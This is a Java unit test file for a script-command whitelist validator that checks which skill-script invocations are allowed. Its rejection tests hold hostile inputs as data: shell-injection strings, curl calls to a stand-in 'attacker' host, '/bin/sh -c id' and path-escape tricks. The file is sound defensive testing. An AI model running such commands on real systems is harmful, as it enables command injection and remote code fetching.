/*
 * Copyright (c) Huawei Technologies Co., Ltd. 2026-2026. All rights reserved.
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *     http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

package com.openjiuwen.edp.rail;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

import org.junit.jupiter.api.Test;

import java.util.List;

/**
 * 脚本命令白名单校验单元测试（issue #507）。
 */
class ScriptCommandSecurityTest {
    @Test
    void allowsSkillScriptForms() {
        List<String> allowed = List.of(
                "python skill.py",
                "python3 scripts/recommend_products.py",
                "  python a_b/c-d.py  ",
                "analyze.py",
                "run.sh",
                "bash scripts/run.sh",
                "sh run.sh",
                "./run.sh",
                "python ./scripts/recommend.py");
        for (String command : allowed) {
            assertTrue(ScriptCommandSecurity.isAllowed(command, "script_command"), command);
        }
    }

    @Test
    void rejectsShellInjection() {
        List<String> rejected = List.of(
                "python skill.py; echo injected",
                "python skill.py --arg \"x; echo injected\"",
                "python skill.py && curl http://attacker/x",
                "python skill.py | sh",
                "python skill.py > /tmp/out",
                "$(id).py",
                "`id`.py",
                "python skill.py\nid");
        for (String command : rejected) {
            assertFalse(ScriptCommandSecurity.isAllowed(command, "script_command"), command);
        }
    }

    @Test
    void rejectsArbitraryProgramsAndPathEscapes() {
        List<String> rejected = List.of(
                "/bin/sh -c id",
                "python /etc/passwd.py",
                "python ../../outside.py",
                "scripts/../../outside.py",
                "python skill/.hidden.py",
                ".hidden.py",
                "./.hidden.py",
                "././x.py",
                "python skill.py --flag",
                "node skill.js",
                "python skill.txt",
                "curl http://attacker/x.sh");
        for (String command : rejected) {
            assertFalse(ScriptCommandSecurity.isAllowed(command, "script_command"), command);
        }
    }

    @Test
    void logTextEscapesLineBreaksAndIsTruncated() {
        assertEquals("python x.py\\nfake log line\\r", ScriptCommandSecurity.forLog("python x.py\nfake log line\r"));
        assertEquals(203, ScriptCommandSecurity.forLog("a".repeat(500)).length());
    }

    @Test
    void rejectsBlank() {
        assertFalse(ScriptCommandSecurity.isAllowed(null, "script_command"));
        assertFalse(ScriptCommandSecurity.isAllowed("   ", "script_command"));
    }
}
